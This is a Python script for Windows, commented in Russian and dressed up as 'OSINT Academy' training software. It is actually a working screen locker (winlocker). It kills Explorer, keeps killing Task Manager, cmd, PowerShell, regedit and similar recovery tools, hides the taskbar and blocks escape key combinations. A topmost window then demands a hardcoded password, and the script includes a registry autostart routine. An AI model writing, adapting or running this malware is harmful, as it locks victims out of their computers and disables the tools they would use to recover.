# python, osint_training.py, win10/11, python 3.11+
# Требуется: pip install pywin32 keyboard
# Запуск от имени администратора.

import ctypes
import os
import subprocess
import sys
import time
import win32con
import win32gui
import win32api
import winreg

PASSWORD = "NIGEI"
WINDOW_TITLE = "OSINT Academy"
LOCK_MSG = "OSINT ACADEMY\n\nКурс временно приостановлен\nВведите код доступа преподавателя"
BUTTON_TEXT = "Войти в курс"
AUTOSTART_NAME = "OSINT_Training"

TASKBAR_HIDE = True
KILL_EXPLORER = True
AUTOSTART_PATH = os.path.abspath(sys.argv[0])

user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False

def set_autostart():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, AUTOSTART_NAME, 0, winreg.REG_SZ,
            f'"{sys.executable}" "{AUTOSTART_PATH}"')
        winreg.CloseKey(key)
        print("[+] Автозапуск установлен.")
    except Exception as e:
        print("[-] Автозапуск:", e)

def remove_autostart():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(key, AUTOSTART_NAME)
        winreg.CloseKey(key)
        print("[+] Автозапуск удалён.")
    except Exception:
        pass

def kill_bad_guys():
    bad = ["taskmgr.exe", "cmd.exe", "powershell.exe", "regedit.exe",
           "taskkill.exe", "mmc.exe", "wscript.exe", "cscript.exe"]
    for name in bad:
        subprocess.call(["taskkill", "/f", "/im", name],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def hide_taskbar():
    for cls in ["Shell_TrayWnd", "Shell_SecondaryTrayWnd"]:
        hwnd = win32gui.FindWindow(cls, None)
        if hwnd:
            win32gui.ShowWindow(hwnd, win32con.SW_HIDE)

def block_keys():
    import keyboard
    blocked = [
        "windows", "left windows", "right windows",
        "alt+tab", "alt+esc", "alt+f4",
        "ctrl+esc", "ctrl+shift+esc",
    ]
    for combo in blocked:
        try:
            if "+" in combo:
                keyboard.add_hotkey(combo, lambda: None, suppress=True)
            else:
                keyboard.block_key(combo)
        except Exception:
            pass

class TrainingWindow:
    def __init__(self):
        self.hwnd = None
        self.edit_hwnd = None
        self.btn_hwnd = None
        self.label_hwnd = None

    def _register_class(self):
        wc = win32gui.WNDCLASS()
        wc.lpfnWndProc = self.wnd_proc
        wc.lpszClassName = "OSINTTrainingWindow"
        wc.hInstance = win32api.GetModuleHandle(None)
        wc.hbrBackground = win32con.COLOR_BLACK
        try:
            win32gui.RegisterClass(wc)
        except Exception:
            pass

    def create(self):
        self._register_class()
        style = win32con.WS_POPUP | win32con.WS_VISIBLE
        ex_style = win32con.WS_EX_TOPMOST | win32con.WS_EX_TOOLWINDOW
        self.hwnd = win32gui.CreateWindowEx(
            ex_style, "OSINTTrainingWindow", WINDOW_TITLE, style,
            0, 0, win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1),
            0, 0, win32api.GetModuleHandle(None), None)
        win32gui.ShowWindow(self.hwnd, win32con.SW_SHOW)
        self._create_controls()
        return self.hwnd

    def _create_controls(self):
        w, h = win32api.GetSystemMetrics(0), win32api.GetSystemMetrics(1)
        cx, cy = w // 2, h // 2

        self.label_hwnd = win32gui.CreateWindow(
            "STATIC", LOCK_MSG,
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.SS_CENTER,
            cx - 300, cy - 140, 600, 100,
            self.hwnd, 0, win32api.GetModuleHandle(None), None)
        win32gui.SendMessage(self.label_hwnd, win32con.WM_SETFONT,
            win32gui.GetStockObject(win32con.DEFAULT_GUI_FONT), True)

        self.edit_hwnd = win32gui.CreateWindowEx(
            win32con.WS_EX_CLIENTEDGE, "EDIT", "",
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.ES_PASSWORD | win32con.ES_CENTER,
            cx - 150, cy - 20, 300, 30,
            self.hwnd, 1001, win32api.GetModuleHandle(None), None)
        win32gui.SendMessage(self.edit_hwnd, win32con.WM_SETFONT,
            win32gui.GetStockObject(win32con.DEFAULT_GUI_FONT), True)

        self.btn_hwnd = win32gui.CreateWindow(
            "BUTTON", BUTTON_TEXT,
            win32con.WS_CHILD | win32con.WS_VISIBLE | win32con.BS_DEFPUSHBUTTON,
            cx - 90, cy + 30, 180, 32,
            self.hwnd, 1002, win32api.GetModuleHandle(None), None)
        win32gui.SendMessage(self.btn_hwnd, win32con.WM_SETFONT,
            win32gui.GetStockObject(win32con.DEFAULT_GUI_FONT), True)

    def unlock(self):
        pwd = win32gui.GetWindowText(self.edit_hwnd)
        if pwd == PASSWORD:
            # remove_autostart()
            win32gui.DestroyWindow(self.hwnd)
            self.hwnd = None
            return True
        win32gui.SetWindowText(self.edit_hwnd, "")
        win32gui.MessageBox(self.hwnd, "Неверный код доступа", WINDOW_TITLE,
            win32con.MB_OK | win32con.MB_ICONERROR)
        return False

    def wnd_proc(self, hwnd, msg, wparam, lparam):
        if msg == win32con.WM_PAINT:
            hdc, ps = win32gui.BeginPaint(hwnd)
            rect = win32gui.GetClientRect(hwnd)
            win32gui.FillRect(hdc, rect, win32gui.GetStockObject(win32con.BLACK_BRUSH))
            win32gui.EndPaint(hwnd, ps)
            return 0
        if msg == win32con.WM_CLOSE:
            return 0
        if msg == win32con.WM_COMMAND and lparam == self.btn_hwnd:
            self.unlock()
            return 0
        if msg == win32con.WM_KEYDOWN:
            if wparam == win32con.VK_RETURN:
                self.unlock()
                return 0
            if wparam == win32con.VK_ESCAPE:
                return 0
        return win32gui.DefWindowProc(hwnd, msg, wparam, lparam)

def main():
    if not is_admin():
        print("Запусти от имени администратора.")
        return
    # set_autostart()
    if KILL_EXPLORER:
        subprocess.call(["taskkill", "/f", "/im", "explorer.exe"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    lock = TrainingWindow()
    lock.create()
    try:
        block_keys()
    except Exception as e:
        print("block_keys:", e)
    running = True
    while running:
        kill_bad_guys()
        if TASKBAR_HIDE:
            hide_taskbar()
        win32gui.PumpWaitingMessages()
        if lock.hwnd is None:
            running = False
        time.sleep(0.05)
    subprocess.call(["explorer.exe"])

if __name__ == "__main__":
    main()
